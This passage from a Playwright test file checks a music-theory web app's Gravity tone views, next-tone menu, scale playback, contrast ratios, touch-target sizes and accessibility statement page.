      scrolls: b.scrollWidth > b.clientWidth + 1, tab: b.getAttribute('tabindex'),
    })));
    assert.ok(boxes.length > 5);
    for (const b of boxes) assert.equal(b.tab, b.scrolls ? '0' : null, `${width}: scrolls=${b.scrolls} tabindex=${b.tab}`);
    if (width === 390) assert.ok(boxes.some((b) => b.scrolls), 'some staves scroll on a phone');
    assert.deepEqual(problems, []);
    await page.close();
  }
});

test('phones: piano keys are at least 44 px wide (white) and 29 px (black) at 320 px (David, 2026-12-16)', async () => {
  const { page } = await open('/');
  await page.setViewportSize({ width: 320, height: 700 });
  const size = await page.evaluate(() => ({
    white: document.querySelector('.key-white rect').getBoundingClientRect().width,
    black: document.querySelector('.key-black rect').getBoundingClientRect().width,
  }));
  assert.ok(size.white >= 44, `white key ${size.white}`);
  assert.ok(size.black >= 29, `black key ${size.black}`);
  await page.close();
});

test('phones: Gravity dots are at least 44 px across at 320 px wide (David, 2026-12-16)', async () => {
  const { page } = await open('/#gravity');
  await page.setViewportSize({ width: 320, height: 700 });
  const d = await page.evaluate(() => document.querySelector('#gravity-circle .gnode circle').getBoundingClientRect().width);
  assert.ok(d >= 44, `dot ${d}`);
  await page.close();
});

test('Gravity: Next tone and Previous tone step round the ladder, say where they are, and are 44 px tall (David, 2026-12-16)', async () => {
  const { page, problems } = await open('/#gravity');
  const next = page.getByRole('button', { name: 'Next tone' });
  const prev = page.getByRole('button', { name: 'Previous tone' });
  for (const b of [next, prev]) assert.ok((await b.boundingBox()).height >= 44);
  await next.click();
  assert.match(await page.textContent('#gravity-note'), /rank 2 of 12/);
  assert.equal(await page.locator('#gravity-circle .gnode[tabindex="0"]').getAttribute('data-rank'), '2');
  await prev.click();
  await prev.click();
  assert.match(await page.textContent('#gravity-note'), /rank 12 of 12/);
  assert.deepEqual(problems, []);
  await page.close();
});

// ---------- Gravity: choose the next tone (David, 2026-12-22) ----------
const nextMenu = (page) => page.$eval('#gravity-next-choice', (s) => ({
  value: s.value, shown: s.selectedOptions[0].textContent,
  groups: [...s.querySelectorAll('optgroup')].map((g) => [g.label, [...g.children].map((o) => o.textContent)]),
  all: [...s.options].map((o) => o.textContent),
}));

test('Gravity: the next tone follows the gravity order by default, and the menu names it', async () => {
  const { page, problems } = await open('/#gravity');
  const menu = page.getByLabel('Next tone to play');
  assert.ok((await menu.boundingBox()).height >= 44);
  let m = await nextMenu(page);
  assert.equal(m.shown, 'In gravity order: G');
  assert.equal(m.all.length, 13);
  assert.equal(m.all[2], 'G (degree 5, rank 2)');
  await page.click('#gravity-next');
  assert.match(await page.textContent('#gravity-note'), /^G: rank 2 of 12/);
  assert.equal((await nextMenu(page)).shown, 'In gravity order: D');
  await page.locator('.gnode[data-rank="12"]').click();
  assert.equal((await nextMenu(page)).shown, 'In gravity order: C');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Gravity: a chosen next tone is silent until Next tone, plays once, then the order carries on from it', async () => {
  const { page, problems } = await open('/#gravity');
  const before = await page.textContent('#gravity-note');
  await page.getByLabel('Next tone to play').selectOption({ label: 'B♭ (degree ♭7, rank 10)' });
  await page.waitForTimeout(150);
  assert.equal(await page.textContent('#gravity-note'), before);
  assert.equal(await page.textContent('#gravity-status'), 'Silent.');
  await page.click('#gravity-next');
  assert.match(await page.textContent('#gravity-note'), /^B♭: rank 10 of 12/);
  const m = await nextMenu(page);
  assert.equal(m.value, '');
  assert.equal(m.shown, 'In gravity order: F');
  await page.click('#gravity-next');
  assert.match(await page.textContent('#gravity-note'), /^F: rank 11 of 12/);
  // Previous tone never uses the choice, and leaves it waiting.
  await page.getByLabel('Next tone to play').selectOption('5');
  await page.click('#gravity-prev');
  assert.match(await page.textContent('#gravity-note'), /rank 10 of 12/);
  assert.equal((await nextMenu(page)).value, '5');
  assert.deepEqual(problems, []);
  await page.close();
});

test('Gravity: with a scale shown, the menu lists its tones first; a redraw keeps the choice, a new tonic clears it', async () => {
  const { page, problems } = await open('/#gravity');
  const menu = page.getByLabel('Next tone to play');
  await menu.selectOption('10');
  await page.selectOption('#gravity-overlay', 'lydian-flat-seventh');
  let m = await nextMenu(page);
  assert.equal(m.value, '10');
  assert.deepEqual(m.groups.map(([label, tones]) => [label, tones.map((t) => t.split(' ')[0])]), [
    ['In Lydian Flat Seventh', ['C', 'D', 'E', 'F♯', 'G', 'A', 'B♭']],
    ['Outside it', ['B', 'G♯', 'E♭', 'F', 'D♭']],
  ]);
  await page.click('#gravity-layout-well');
  assert.equal((await nextMenu(page)).value, '10');
  await page.selectOption('#gravity-tonic', 'D');
  m = await nextMenu(page);
  assert.equal(m.value, 'scale');
  assert.equal(m.shown, 'In scale order: E');
  assert.equal(m.all.length, 14);
  assert.deepEqual(problems, []);
  await page.close();
});

// Next tone and Previous tone walk the shown scale (David, 2026-12-22).
const tonesHeard = async (page, button, times) => {
  const heard = [];
  for (let i = 0; i < times; i++) {
    await page.click(button);
    heard.push((await page.textContent('#gravity-note')).split(':')[0]);
  }
  return heard;
};

test('Gravity: with a scale shown, Next tone and Previous tone play it in scale order', async () => {
  const { page, problems } = await open('/#gravity');
  await page.selectOption('#gravity-overlay', 'lydian');
  let m = await nextMenu(page);
  assert.equal(m.value, 'scale');
  assert.equal(m.shown, 'In scale order: D');
  assert.deepEqual(await tonesHeard(page, '#gravity-next', 8), ['D', 'E', 'F♯', 'G', 'A', 'B', 'C', 'D']);
  assert.match(await page.textContent('#gravity-note'), /rank 3 of 12.*Tone 2 of 7 in Lydian\.$/);
  assert.deepEqual(await tonesHeard(page, '#gravity-prev', 3), ['C', 'B', 'A']);
  // From a tone outside the scale, the walk joins at the nearest scale tone that way.
  await page.locator('.gnode[data-rank="11"]').click(); // F
  assert.deepEqual(await tonesHeard(page, '#gravity-next', 1), ['F♯']);
  await page.locator('.gnode[data-rank="11"]').click();
  assert.deepEqual(await tonesHeard(page, '#gravity-prev', 1), ['E']);
  // A single chosen tone plays once, then scale order carries on.
  await page.selectOption('#gravity-next-choice', '4'); // A
  assert.deepEqual(await tonesHeard(page, '#gravity-next', 2), ['A', 'B']);
  // Another scale: its own tones, all eight of them.
  await page.selectOption('#gravity-overlay', 'auxiliary-diminished-blues');
  await page.locator('.gnode[data-rank="1"]').click();
  assert.deepEqual(await tonesHeard(page, '#gravity-next', 8), ['D♭', 'E♭', 'E', 'F♯', 'G', 'A', 'B♭', 'C']);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Gravity: gravity order stays available with a scale shown, and returns when the scale is hidden', async () => {
  const { page, problems } = await open('/#gravity');
  await page.selectOption('#gravity-overlay', 'lydian-augmented');
  await page.selectOption('#gravity-next-choice', '');
  assert.deepEqual(await tonesHeard(page, '#gravity-next', 2), ['G', 'D']);
  assert.doesNotMatch(await page.textContent('#gravity-note'), /Tone \d/);
  await page.click('#gravity-layout-hill'); // a redraw keeps the order chosen
  assert.equal((await nextMenu(page)).shown, 'In gravity order: A');
  await page.selectOption('#gravity-overlay', 'lydian');
  assert.equal((await nextMenu(page)).value, 'scale');
  await page.selectOption('#gravity-overlay', '');
  const m = await nextMenu(page);
  assert.equal(m.value, '');
  assert.equal(m.shown, 'In gravity order: A');
  assert.equal(m.all.length, 13);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Gravity: scale order rises in pitch from the tonic, up to the tonic above', async () => {
  const { page } = await open('/#gravity');
  await page.selectOption('#gravity-tonic', 'A');
  await page.selectOption('#gravity-overlay', 'lydian');
  await page.locator('.gnode[data-rank="1"]').click();
  await page.waitForFunction(() => /^Playing/.test(document.getElementById('gravity-status').textContent));
  await page.evaluate(async () => {
    window.__midis = [];
    const { app: { engine } } = await import('/js/main.js');
    const note = engine.note.bind(engine);
    engine.note = (midi, ...rest) => { window.__midis.push(midi); return note(midi, ...rest); };
  });
  for (let n = 1; n <= 8; n++) {
    await page.click('#gravity-next');
    await page.waitForFunction((k) => window.__midis.length >= k, n);
  }
  assert.deepEqual(await page.evaluate(() => window.__midis), [71, 73, 75, 76, 78, 80, 81, 71]);
  await page.close();
});

test('Gravity: a sounding tone keeps its letter readable, at least 5:1, in both themes', async () => {
  const { page } = await open('/#gravity');
  await page.evaluate(COLOUR_KIT);
  for (const theme of ['dark', 'light']) {
    await setTheme(page, theme);
    for (const layout of ['circle', 'spiral', 'well', 'hill']) {
      await page.click(`#gravity-layout-${layout}`);
      for (const rank of [1, 3, 10]) {
        const worst = await page.evaluate(([k, inside]) => {
          const g = document.querySelector(`.gnode[data-rank="${k}"]`);
          g.classList.add('is-sounding');
          const fill = (q) => __rgb(getComputedStyle(g.querySelector(q)).fill);
          // The number sits inside the dot in every drawing but the circle, where it is on the card.
          const words = Math.min(__ratio(fill('.gdot'), fill('.gname')), __ratio(inside ? fill('.gdot') : __behind(g.closest('.card')), fill('.grank')));
          g.classList.remove('is-sounding');
          return words;
        }, [rank, layout !== 'circle']);
        assert.ok(worst >= 5, `${theme}, ${layout}, rank ${rank}: ${worst.toFixed(2)}:1`);
      }
    }
  }
  await page.close();
});

test('Gravity: the Next tone to play menu has an edge of at least 3:1 in both themes (WCAG 1.4.11)', async () => {
  const { page } = await open('/#gravity');
  await page.evaluate(COLOUR_KIT);
  for (const theme of ['dark', 'light']) {
    await setTheme(page, theme);
    const edge = await page.$eval('#gravity-next-choice', (el) => {
      const behind = __behind(el.parentElement);
      const [r, g, b, alpha] = __rgb(getComputedStyle(el).borderTopColor);
      const a = alpha / 255;
      return __ratio([r, g, b].map((v, i) => v * a + behind[i] * (1 - a)), behind);
    });
    assert.ok(edge >= 3, `${theme}: ${edge.toFixed(2)}:1`);
  }
  await page.close();
});

test('Learn: the in-between diminished chord section draws C♯°7 on its staff and loads it into Practice (David, 2026-12-16)', async () => {
  const { page, problems } = await open('/#learn');
  const sec = page.locator('#learn-passing-diminished');
  await sec.scrollIntoViewIfNeeded();
  const label = await sec.locator('.learn-staff svg').getAttribute('aria-label');
  assert.match(label, /C sharp diminished 7: Bass staff: C sharp 2/);
  assert.match(label, /D minor 7: Bass staff: D2/);
  await sec.locator('.learn-foot a').click();
  await page.waitForFunction(() => /CΔ7/.test(document.getElementById('chord-name')?.textContent || ''));
  assert.deepEqual(problems, []);
  await page.close();
});

// ---------- Accessibility statement (David, 2026-12-16; UX rule 5) ----------
test('the accessibility statement loads under the real headers, in both themes, and fits 320 px', async () => {
  for (const theme of ['dark', 'light']) {
    const page = await browser.newPage({ viewport: { width: 320, height: 800 } });
    const problems = [];
    page.on('console', (m) => { if (/Content Security Policy|Refused to/.test(m.text())) problems.push(m.text()); });
    page.on('pageerror', (e) => problems.push(String(e)));
    await page.addInitScript((t) => { try { localStorage.setItem('lce.theme', JSON.stringify(t)); } catch {} }, theme);
    const res = await page.goto(`${server.url}/accessibility.html`);
    assert.equal(res.status(), 200);
    assert.equal(await page.evaluate(() => document.documentElement.getAttribute('data-theme')), theme);
    assert.equal(await page.evaluate(() => document.documentElement.scrollWidth), 320, theme);
    assert.equal(await page.locator('h1').count(), 1);
    assert.deepEqual(await page.locator('h2').allTextContents(), ['The standard', 'What is in place', 'Known gaps', 'Tell me about a problem']);
    assert.deepEqual(problems, [], theme);
    await page.close();
  }
});

test('the accessibility statement: skip link, a way back, Back to top and links 44 px tall; the app links to it', async () => {
  const page = await browser.newPage({ viewport: { width: 390, height: 800 } });
  await page.goto(`${server.url}/accessibility.html`);
  await page.keyboard.press('Tab');
  assert.equal(await page.evaluate(() => document.activeElement.textContent.trim()), 'Skip to content');
  const tall = await page.locator('.tabs a, .view-end .to-top, .view-end-links a').evaluateAll((els) => els.map((e) => [e.textContent.trim(), Math.round(e.getBoundingClientRect().height)]));
  for (const [name, h] of tall) assert.ok(h >= 44, `${name} is ${h} px tall`);
  assert.equal(await page.locator('a[href="./"]').first().isVisible(), true);
  await page.close();
  const app = await fresh();
  await app.locator('.app-footer a', { hasText: 'Accessibility statement' }).click();
  await app.waitForURL(/accessibility/);
  assert.equal(await app.locator('h1').textContent(), 'Accessibility statement');
  await app.close();
});

// ---------- Gravity: a spiral of fifths beside the circle (docs/superpowers/specs/2026-12-19-gravity-spiral-design.md) ----------

test('gravity spiral: the switch shows the order on a helix of fifths, and is remembered', async () => {
  const { page, problems } = await open('/#gravity');
  assert.equal(await page.getAttribute('#gravity-layout-circle', 'aria-pressed'), 'true');
  assert.equal(await page.isVisible('#gravity-turn-left'), false);
  await page.click('#gravity-layout-spiral');
  assert.equal(await page.getAttribute('#gravity-layout-spiral', 'aria-pressed'), 'true');
  assert.equal(await page.getAttribute('#gravity-layout-circle', 'aria-pressed'), 'false');
  assert.equal(await page.getAttribute('#gravity-circle', 'data-layout'), 'spiral');
  assert.equal(await page.locator('#gravity-circle .gnode').count(), 12);
  const ghosts = page.locator('#gravity-circle .gghost');
  assert.equal(await ghosts.count(), 2);
  assert.deepEqual((await ghosts.locator('text').allTextContents()).sort(), ['A♭', 'C♯']);
  for (const g of await ghosts.all()) assert.equal(await g.getAttribute('aria-hidden'), 'true');
  assert.equal(await page.isVisible('#gravity-turn-left'), true);
  assert.equal(await page.isVisible('#gravity-turn-right'), true);
  assert.match(await page.textContent('#gravity-hint'), /spiral/);
  assert.match(await page.textContent('#gravity-hint'), /inferred/);
  await page.reload();
  await page.waitForFunction(() => document.getElementById('gravity-circle')?.dataset.layout === 'spiral' && document.querySelectorAll('#gravity-circle .gnode').length === 12);
  await page.click('#gravity-layout-circle');
  assert.equal(await page.getAttribute('#gravity-circle', 'data-layout'), 'circle');
  assert.equal(await page.locator('#gravity-circle .gghost').count(), 0);
  assert.equal(await page.isVisible('#gravity-turn-left'), false);
  assert.deepEqual(problems, []);
  await page.close();
});

test('gravity spiral: turning keeps the walk, the sound and the scale overlay', async () => {
  const { page, problems } = await open('/#gravity');
  await page.click('#gravity-layout-spiral');
  await page.locator('#gravity-circle .gnode[tabindex="0"]').focus();
  await page.keyboard.press('ArrowRight');
  const dot = page.locator('#gravity-circle .gnode[data-rank="2"] .gdot');
  const before = await dot.getAttribute('cx');
  await page.click('#gravity-turn-right');
  assert.notEqual(await dot.getAttribute('cx'), before);
  assert.equal(await page.getAttribute('#gravity-circle .gnode[data-rank="2"]', 'tabindex'), '0');
  await page.locator('#gravity-circle .gnode[data-rank="2"]').focus();
  await page.keyboard.press('Enter');
  assert.match(await page.textContent('#gravity-note'), /rank 2 of 12/);
  await playing(page, '#gravity-status');
  await page.click('#gravity-turn-left');
  await page.selectOption('#gravity-overlay', 'lydian');
  assert.equal(await page.locator('#gravity-circle .gnode .gmark').count(), 7);
  await page.click('#gravity-stop');
  assert.deepEqual(problems, []);
  await page.close();
});

test('gravity spiral: fits a 320 px phone in both themes, with readable edges', async () => {
  for (const theme of ['dark', 'light']) {
    const { page, problems } = await open('/#gravity');
    await page.setViewportSize({ width: 320, height: 800 });
    await setTheme(page, theme);
    await page.evaluate(COLOUR_KIT);
    await page.click('#gravity-layout-spiral');
    const r = await page.evaluate(() => {
      const svg = document.getElementById('gravity-circle');
      const bg = __behind(svg);
      const edge = (c) => __ratio(__rgb(getComputedStyle(c).stroke), bg);
      return {
        wide: document.documentElement.scrollWidth,
        sizes: [...svg.querySelectorAll('.gnode .gdot')].map((c) => c.getBoundingClientRect().width),
        nodeEdges: [...svg.querySelectorAll('.gnode .gdot')].map(edge),
        ghostEdges: [...svg.querySelectorAll('.gghost circle')].map(edge),
      };
    });
    assert.ok(r.wide <= 320, `${theme}: page is ${r.wide} px wide`);
    for (const w of r.sizes) assert.ok(w >= 24, `${theme}: a dot is only ${w.toFixed(1)} px`);
    for (const c of [...r.nodeEdges, ...r.ghostEdges]) assert.ok(c >= 3, `${theme}: an edge is ${c.toFixed(2)}:1`);
    assert.deepEqual(problems, []);
    await page.close();
  }
});

// Gravity drawn four ways, each with the staff's weight balls (David, 2026-12-22).
test('gravity views: circle, spiral, well and hill each show twelve numbered tones with their weight balls, and the choice is remembered', async () => {
  const { page, problems } = await open('/#gravity');
  for (const id of ['spiral', 'well', 'hill', 'circle']) {
    await page.click(`#gravity-layout-${id}`);
    const r = await page.evaluate(() => {
      const svg = document.getElementById('gravity-circle');
      return {
        layout: svg.dataset.layout,
        pressed: [...document.querySelectorAll('.gravity-layout-switch .btn')].filter((b) => b.getAttribute('aria-pressed') === 'true').map((b) => b.id),
        ranks: [...svg.querySelectorAll('.gnode')].map((g) => [g.dataset.rank, g.querySelector('.grank').textContent, g.querySelector('.gravity-dot').dataset.rank]),
        radii: [...svg.querySelectorAll('.gnode .gravity-dot')].map((c) => +c.getAttribute('r')),
        out: [...svg.querySelectorAll('.gnode')].filter((g) => g.querySelector('.gravity-dot.is-out')).map((g) => +g.dataset.rank),
        hint: document.getElementById('gravity-hint').textContent,
        turn: !document.getElementById('gravity-turn').hidden,
      };
    });
    assert.equal(r.layout, id);
    assert.deepEqual(r.pressed, [`gravity-layout-${id}`]);
    assert.deepEqual(r.ranks, Array.from({ length: 12 }, (_, i) => Array(3).fill(String(i + 1))));
    assert.ok(r.radii.every((v, i) => !i || v < r.radii[i - 1]), `${id}: lighter further from home`);
    assert.deepEqual(r.out, [8, 9, 10, 11, 12]);
    assert.match(r.hint, new RegExp(`Tab to the ${id}`));
    if (id === 'well' || id === 'hill') { assert.match(r.hint, /not a measured pull/); assert.match(r.hint, /inferred/); }
    assert.equal(r.turn, id === 'spiral');
  }
  assert.equal(await page.locator('#gravity-key .gravity-dot').count(), 12);
  assert.equal(await page.getAttribute('#gravity-key', 'aria-hidden'), 'true');
  assert.match(await page.textContent('.gravity-key'), /Heaviest is home\. Hollow is outside the Lydian scale\./);
  await page.click('#gravity-layout-hill');
  await page.reload();
  await page.waitForFunction(() => document.getElementById('gravity-circle')?.dataset.layout === 'hill' && document.querySelectorAll('.gnode').length === 12);
  assert.deepEqual(problems, []);
  await page.close();
});

test('gravity views: at 320 px nothing overlaps or spills, tones are easy to press, and edges and text read in both themes', async () => {
  for (const theme of ['dark', 'light']) {
    const { page, problems } = await open('/#gravity');
    await page.setViewportSize({ width: 320, height: 800 });
    await setTheme(page, theme);
    await page.evaluate(COLOUR_KIT);
    for (const [id, least] of [['circle', 44], ['spiral', 24], ['well', 44], ['hill', 24]]) {
      await page.click(`#gravity-layout-${id}`);
      const r = await page.evaluate(() => {
        const svg = document.getElementById('gravity-circle'), bg = __behind(svg), box = svg.getBoundingClientRect();
        const c = (e) => { const b = e.getBoundingClientRect(); return { x: b.x + b.width / 2, y: b.y + b.height / 2, r: b.width / 2, right: b.right, left: b.left, top: b.top, bottom: b.bottom }; };
        const nodes = [...svg.querySelectorAll('.gnode')].map((g) => ({ rank: g.dataset.rank, dot: c(g.querySelector('.gdot')), hit: c(g.querySelector('.ghit') ?? g.querySelector('.gdot')), ball: c(g.querySelector('.gravity-ring')), num: c(g.querySelector('.grank')), g }));
        const gap = (a, b) => Math.hypot(a.x - b.x, a.y - b.y) - a.r - b.r;
        const hits = (a, b) => a.left < b.right && b.left < a.right && a.top < b.bottom && b.top < a.bottom;
        const bad = [];
        for (const a of nodes) {
          if (hits(a.ball, a.num)) bad.push(`ball on number ${a.rank}`);
          for (const e of [a.dot, a.ball, a.num]) if (e.left < box.left - 0.5 || e.right > box.right + 0.5 || e.top < box.top - 0.5 || e.bottom > box.bottom + 0.5) bad.push(`outside the figure ${a.rank}`);
          for (const b of nodes) if (a !== b) {
            if (gap(a.hit, b.hit) < 0) bad.push(`targets ${a.rank} and ${b.rank}`);
            if (gap(a.ball, b.dot) < 0 || gap(a.ball, b.ball) < 0) bad.push(`ball ${a.rank} on ${b.rank}`);
          }
        }
        const ink = (e, on) => __ratio(__rgb(getComputedStyle(e).fill), on);
        const k = box.width / svg.viewBox.baseVal.width, inDot = svg.dataset.layout !== 'circle';
        return {
          bad, wide: document.documentElement.scrollWidth,
          size: Math.min(...nodes.map((n) => n.hit.r * 2)),
          edges: Math.min(...[...svg.querySelectorAll('.gnode .gdot, .gnode .gravity-ring, .gedge')].map((e) => __ratio(__rgb(getComputedStyle(e).stroke), bg))),
          text: Math.min(...nodes.flatMap(({ g }) => { const f = __rgb(getComputedStyle(g.querySelector('.gdot')).fill); return [ink(g.querySelector('.gname'), f), ink(g.querySelector('.grank'), inDot ? f : bg)]; }), ...[...svg.querySelectorAll('.gside')].map((e) => ink(e, bg))),
          name: parseFloat(getComputedStyle(svg.querySelector('.gname')).fontSize) * k, num: parseFloat(getComputedStyle(svg.querySelector('.grank')).fontSize) * k,
          switches: Math.min(...[...document.querySelectorAll('.gravity-layout-switch .btn')].flatMap((b) => [b.offsetWidth, b.offsetHeight])),
        };
      });
      const at = `${theme} ${id}: ${JSON.stringify(r)}`;
      assert.deepEqual(r.bad, [], at);
      assert.ok(r.wide <= 320 && r.size >= least && r.switches >= 44, at);
      assert.ok(r.edges >= 3 && r.text >= 5, at);
      assert.ok(r.name >= 11 && r.num >= 9, at);
    }
    assert.deepEqual(problems, []);
    await page.close();
  }
});

test('gravity views: arrow keys, Enter and the scale overlay work in the well and on the hill', async () => {
  const { page, problems } = await open('/#gravity');
  for (const id of ['well', 'hill']) {
    await page.click(`#gravity-layout-${id}`);
    await page.locator('.gnode[tabindex="0"]').focus();
    await page.keyboard.press('Home');
    await page.keyboard.press('ArrowRight');
    await page.keyboard.press('Enter');
    assert.match(await page.textContent('#gravity-note'), /rank 2 of 12/);
    await playing(page, '#gravity-status');
    await page.selectOption('#gravity-overlay', 'lydian');
    assert.equal(await page.locator('#gravity-circle .gmark').count(), 7);
    await page.selectOption('#gravity-overlay', '');
    await page.click('#gravity-stop');
  }
  assert.deepEqual(problems, []);
  await page.close();
});

test('gravity views: in the well, a played tone’s ball rolls home and is gone; never with reduced motion', async () => {
  for (const reducedMotion of ['no-preference', 'reduce']) {
    const { page, problems } = await open('/#gravity');
    await page.emulateMedia({ reducedMotion });
    await page.click('#gravity-layout-well');
    await page.evaluate(() => {
      window.__rolled = 0;
      new MutationObserver((l) => { for (const m of l) for (const n of m.addedNodes) if (n.classList?.contains('groll')) window.__rolled++; }).observe(document.getElementById('gravity-circle'), { childList: true });
    });
    await page.click('.gnode[data-rank="5"]');
    await playing(page, '#gravity-status');
    if (reducedMotion === 'reduce') await page.waitForTimeout(300);
    else await page.waitForFunction(() => window.__rolled === 1 && !document.querySelector('.groll'));
    assert.equal(await page.evaluate(() => window.__rolled), reducedMotion === 'reduce' ? 0 : 1);
    await page.click('#gravity-stop');
    assert.deepEqual(problems, []);
    await page.close();
  }
});

test('gravity spiral: a spelled tonic (F♭, from G♭7) draws without error', async () => {
  const { page, problems } = await open();
  await enterChord(page, 'Gb7');
  await page.click('#tab-gravity');
  await page.click('#gravity-layout-spiral');
  assert.equal(await page.locator('#gravity-circle .gnode').count(), 12);
  assert.match(await page.getAttribute('#gravity-circle .gnode[data-rank="1"]', 'aria-label'), /^F flat\b/);
  assert.equal(await page.locator('#gravity-circle .gghost').count(), 2);
  assert.deepEqual(problems, []);
  await page.close();
});

test('gravity spiral: rank numbers and note names inside the dots read at 5:1 in both themes', async () => {
  for (const theme of ['dark', 'light']) {
    const { page, problems } = await open('/#gravity');
    await setTheme(page, theme);
    await page.evaluate(COLOUR_KIT);
    await page.click('#gravity-layout-spiral');
    const worst = await page.evaluate(() => Math.min(...[...document.querySelectorAll('#gravity-circle .gnode')].flatMap((g) => {
      const fill = __rgb(getComputedStyle(g.querySelector('.gdot')).fill);
      return ['.grank', '.gname'].map((s) => __ratio(__rgb(getComputedStyle(g.querySelector(s)).fill), fill));
    })));
    assert.ok(worst >= 5, `${theme}: weakest text in a dot is ${worst.toFixed(2)}:1`);
    assert.deepEqual(problems, []);
    await page.close();
  }
});

test('gravity spiral: turning never moves the buttons, the hint says how to Tab in, and text stays readable on a phone (review, 2026-12-19)', async () => {
  for (const width of [320, 1280]) {
    const { page, problems } = await open('/#gravity');
    await page.setViewportSize({ width, height: 900 });
    await page.click('#gravity-layout-spiral');
    assert.match(await page.textContent('#gravity-hint'), /Tab to the spiral/);
    const where = async () => page.evaluate(() => { const r = document.getElementById('gravity-turn-right').getBoundingClientRect(); return Math.round(r.top + window.scrollY); });
    const start = await where();
    for (let i = 0; i < 12; i++) {
      await page.click('#gravity-turn-right');
      assert.equal(await where(), start, `${width}px: Turn right moved after ${i + 1} turns`);
    }
    if (width === 320) {
      const px = await page.evaluate(() => {
        const svg = document.getElementById('gravity-circle');
        const k = svg.getBoundingClientRect().width / svg.viewBox.baseVal.width;
        const size = (sel) => parseFloat(getComputedStyle(svg.querySelector(sel)).fontSize) * k;
        return { rank: size('.grank'), name: size('.gname') };
      });
      assert.ok(px.rank >= 9, `rank numbers draw ${px.rank.toFixed(1)} px`);
      assert.ok(px.name >= 11, `note names draw ${px.name.toFixed(1)} px`);
    }
    assert.deepEqual(problems, []);
    await page.close();
  }
});

test('no slashed zeros: rank numbers are in Outfit, and DM Mono takes its zero from Outfit (David, 2026-12-19)', async () => {
  const { page, problems } = await open('/#gravity');
  const fam = (sel) => page.evaluate((s) => getComputedStyle(document.querySelector(s)).fontFamily, sel);
  assert.match(await fam('#gravity-circle .gnode[data-rank="10"] .grank'), /^"?Outfit/);
  await page.click('#gravity-layout-spiral');
  assert.match(await fam('#gravity-circle .gnode[data-rank="10"] .grank'), /^"?Outfit/);
  assert.match(await fam('#chord-text'), /^"?Plain Zero"?, "?DM Mono/);
  const face = await page.evaluate(async () => { await document.fonts.ready; return [...document.fonts].some((f) => f.family.replace(/"/g, '') === 'Plain Zero' && f.unicodeRange.toUpperCase() === 'U+30'); });
  assert.ok(face, 'a Plain Zero face covers only the digit 0');
  const css = await page.evaluate(() => [...document.styleSheets].flatMap((s) => [...s.cssRules]).map((r) => r.cssText).find((t) => t.startsWith('.staff-rank')));
  assert.match(css, /font-family: var\(--sans\)/);
  assert.deepEqual(problems, []);
  await page.close();
});

// Hip voicings (plan 2026-12-21): several examples per card, each read from its notes.
test('Hip voicings: a card shows several examples, each with its reading from the notes', async () => {
  const { page, problems } = await open('/#learn');
  const card = page.locator('#learn-fourths');
  const examples = await card.locator('.learn-example').count();
  assert.ok(examples >= 2 && examples <= 4, `${examples} examples`);
  for (let i = 0; i < examples; i++) {
    const ex = card.locator('.learn-example').nth(i);
    assert.equal(await ex.locator('.hip-reading li').count(), await ex.locator('.learn-chords li').count());
  }
  const first = await card.locator('.hip-reading li').first().textContent();
  assert.match(first, /read from F/);
  assert.match(first, /ranks 4 · 6 5 4 3/);
  assert.deepEqual(problems, []);
  await page.close();
});

test('Hip voicings: the Voice leading staves still read from each chord, as before', async () => {
  const { page } = await open('/#learn');
  // Notation-font glyphs (private-use characters) are stripped; the rest is the chord names and numbers.
  assert.deepEqual(await page.$$eval('#vl-guide-tones .learn-staff', (els) => els.map((e) => e.textContent.replace(/[\ue000-\uf8ff]/g, ''))),
    ['D–711357G711357CΔ711357', 'D–7137G7173CΔ7137']);
  await page.close();
});

test('Hip voicings: no sideways page scroll at 320 px', async () => {
  const page = await browser.newPage({ viewport: { width: 320, height: 640 } });
  await page.goto(server.url + '/#learn');
  await page.waitForSelector('#learn-fourths .learn-example');
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= 320));
  await page.close();
});

test('Learn: the minor ii–V–i plays beside the major one, each chord read from its own Lydian tonic', async () => {
  const { page, problems } = await open('/#learn');
  const section = page.locator('#learn-horizontal');
  assert.equal(await section.locator('.learn-play').count(), 2);
  assert.match(await section.locator('.learn-chords').nth(1).textContent(), /D–7\(♭5\).*G7\(♭9\).*C–7/s);
  await section.locator('.learn-play').nth(1).click();
  await page.waitForFunction(() => /D–7\(♭5\)/.test(document.querySelectorAll('#learn-horizontal .learn-now')[1].textContent));
  await section.locator('.learn-stop').nth(1).click();
  await page.waitForFunction(() => document.getElementById('live').textContent === 'Stopped');
  assert.deepEqual(problems, []);
  await page.close();
});

// Review item (2026-12-21): the inline Try links were 18 px tall; aim for 44 px (WCAG 2.5.5).
test('Learn’s Try links are at least 44 px tall', async () => {
  const { page } = await open('/#learn');
  const links = page.locator('.learn-foot a');
  assert.ok(await links.count() > 0);
  for (const link of await links.all()) {
    if (!(await link.isVisible())) continue;
    const box = await link.boundingBox();
    assert.ok(box.height >= 44, `${await link.textContent()}: ${box.height} px tall`);
  }
  await page.close();
});

// The Gravity view's Sine waves card (docs/superpowers/specs/2026-12-22-sine-waves-card-design.md).
const wavesText = (page) => page.evaluate(() => Object.fromEntries(
  ['tonic-label', 'tone-label', 'pair-caption', 'sum-caption'].map((k) => [k, document.getElementById(`waves-${k}`).textContent])));

test('Sine waves card: sits below the figure and follows the tone and tonic picked above', async () => {
  const { page, problems } = await open('/#gravity');
  assert.ok(await page.evaluate(() => document.getElementById('gravity-root').compareDocumentPosition(document.getElementById('waves')) & Node.DOCUMENT_POSITION_FOLLOWING));
  const tone = async () => (await wavesText(page))['tone-label'];
  assert.match(await tone(), /^G\b.*392\.0/, 'the fifth, before any pick');
  await page.selectOption('#gravity-tonic', 'D');
  assert.match(await tone(), /^A\b/, 'still the fifth when only the tonic changed');
  assert.match((await wavesText(page))['tonic-label'], /^D\b.*293\.7/);
  await page.selectOption('#gravity-tonic', 'C');
  await page.locator('#gravity-circle .gnode[data-rank="5"]').click();
  assert.match(await tone(), /^E\b.*329\.6/);
  await page.locator('#gravity-circle .gnode[data-rank="5"]').focus();
  await page.keyboard.press('ArrowRight');
  assert.match(await tone(), /^B\b.*493\.9/);
  assert.equal(await page.evaluate(() => document.activeElement.dataset.rank), '6', 'focus stays on the circle');
  await page.click('#gravity-next');
  assert.match(await tone(), /^F♯/);
  assert.equal(await page.evaluate(() => document.activeElement.id), 'gravity-next');
  const before = await page.getAttribute('#waves-pair .wave-tone', 'd');
  await page.click('#gravity-next');
  assert.notEqual(await page.getAttribute('#waves-pair .wave-tone', 'd'), before);
